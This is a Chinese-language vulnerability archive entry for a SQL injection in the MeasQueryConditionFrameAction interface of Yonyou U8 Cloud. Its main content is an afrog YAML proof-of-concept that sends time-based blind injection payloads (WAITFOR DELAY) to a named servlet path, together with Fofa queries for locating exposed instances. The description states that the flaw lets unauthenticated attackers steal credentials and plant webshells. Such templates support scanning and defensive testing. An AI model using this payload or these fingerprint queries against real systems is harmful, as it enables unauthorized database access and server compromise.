---
title: 'yongyou-U8-cloud-MeasQueryConditionFrameAction-sqli: 用友U8-Cloud系统接口MeasQueryConditionFrameAction存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-U8-cloud-MeasQueryConditionFrameAction-sqli.yaml
biupoc_url: https://poc.biu.life/ti/iXVzFpYxWCk7JVPygoxVHj6C253-tUuF0i-z8QIpqoIH9U1XmMy5wFCpZboA0XIcmtEPGDkkXj3gArx3ehKojSKU41rC3crPiRAM1GxeybSlgYH6aHYGRf0gEu1L_IvSaCGBwf4rncG8f4vFT2jXgcJW70AFsuabn9FDJw
references:
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MeasQueryConditionFrameAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7424.html
- https://cn-sec.com/archives/2956126.html
- https://xxhglzx.ayit.edu.cn/info/1019/1269.htm
- https://www.secevery.com/toBugInfo?id=1813402753607835650
- https://cn-sec.com/archives/2950267.html
- https://rivers.chaitin.cn/blog/cq94d910lnechd2432pg
- https://www.oscs1024.com/hd/MPS-5o4q-3rf2
---

# yongyou-U8-cloud-MeasQueryConditionFrameAction-sqli: 用友U8-Cloud系统接口MeasQueryConditionFrameAction存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iXVzFpYxWCk7JVPygoxVHj6C253-tUuF0i-z8QIpqoIH9U1XmMy5wFCpZboA0XIcmtEPGDkkXj3gArx3ehKojSKU41rC3crPiRAM1GxeybSlgYH6aHYGRf0gEu1L_IvSaCGBwf4rncG8f4vFT2jXgcJW70AFsuabn9FDJw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友U8 Cloud MeasQueryConditionFrameAction接口处存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。fofa：app="用友-U8-Cloud"Fofa: title=="U8C"

## PoC

```yaml
id: yongyou-U8-cloud-MeasQueryConditionFrameAction-sqli

info:
  name: 用友U8-Cloud系统接口MeasQueryConditionFrameAction存在SQL注入漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    用友U8 Cloud MeasQueryConditionFrameAction接口处存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。
    fofa：app="用友-U8-Cloud"
    Fofa: title=="U8C"
  reference:
    - https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MeasQueryConditionFrameAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: 用友U8,sqli
  created: 2025/01/22

rules:
  r0:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.query.measurequery.MeasQueryConditionFrameAction&method=doCopy&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:5%27--+
    expression: |
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.query.measurequery.MeasQueryConditionFrameAction&method=doCopy&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:10%27--+
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r2:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.query.measurequery.MeasQueryConditionFrameAction&method=doCopy&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:5%27--+
    expression: |
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r3:
    request:
      method: GET
      path: /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.query.measurequery.MeasQueryConditionFrameAction&method=doCopy&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:10%27--+
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yongyou-u8-cloud-measqueryconditionframeaction-sqli-用友u8-cloud系统接口measqueryconditionframea.yaml`](../../pocs/2025/2025_yongyou-u8-cloud-measqueryconditionframeaction-sqli-用友u8-cloud系统接口measqueryconditionframea.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-U8-cloud-MeasQueryConditionFrameAction-sqli.yaml
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3MeasQueryConditionFrameAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7424.html
- https://cn-sec.com/archives/2956126.html
- https://xxhglzx.ayit.edu.cn/info/1019/1269.htm
- https://www.secevery.com/toBugInfo?id=1813402753607835650
- https://cn-sec.com/archives/2950267.html
- https://rivers.chaitin.cn/blog/cq94d910lnechd2432pg
- https://www.oscs1024.com/hd/MPS-5o4q-3rf2
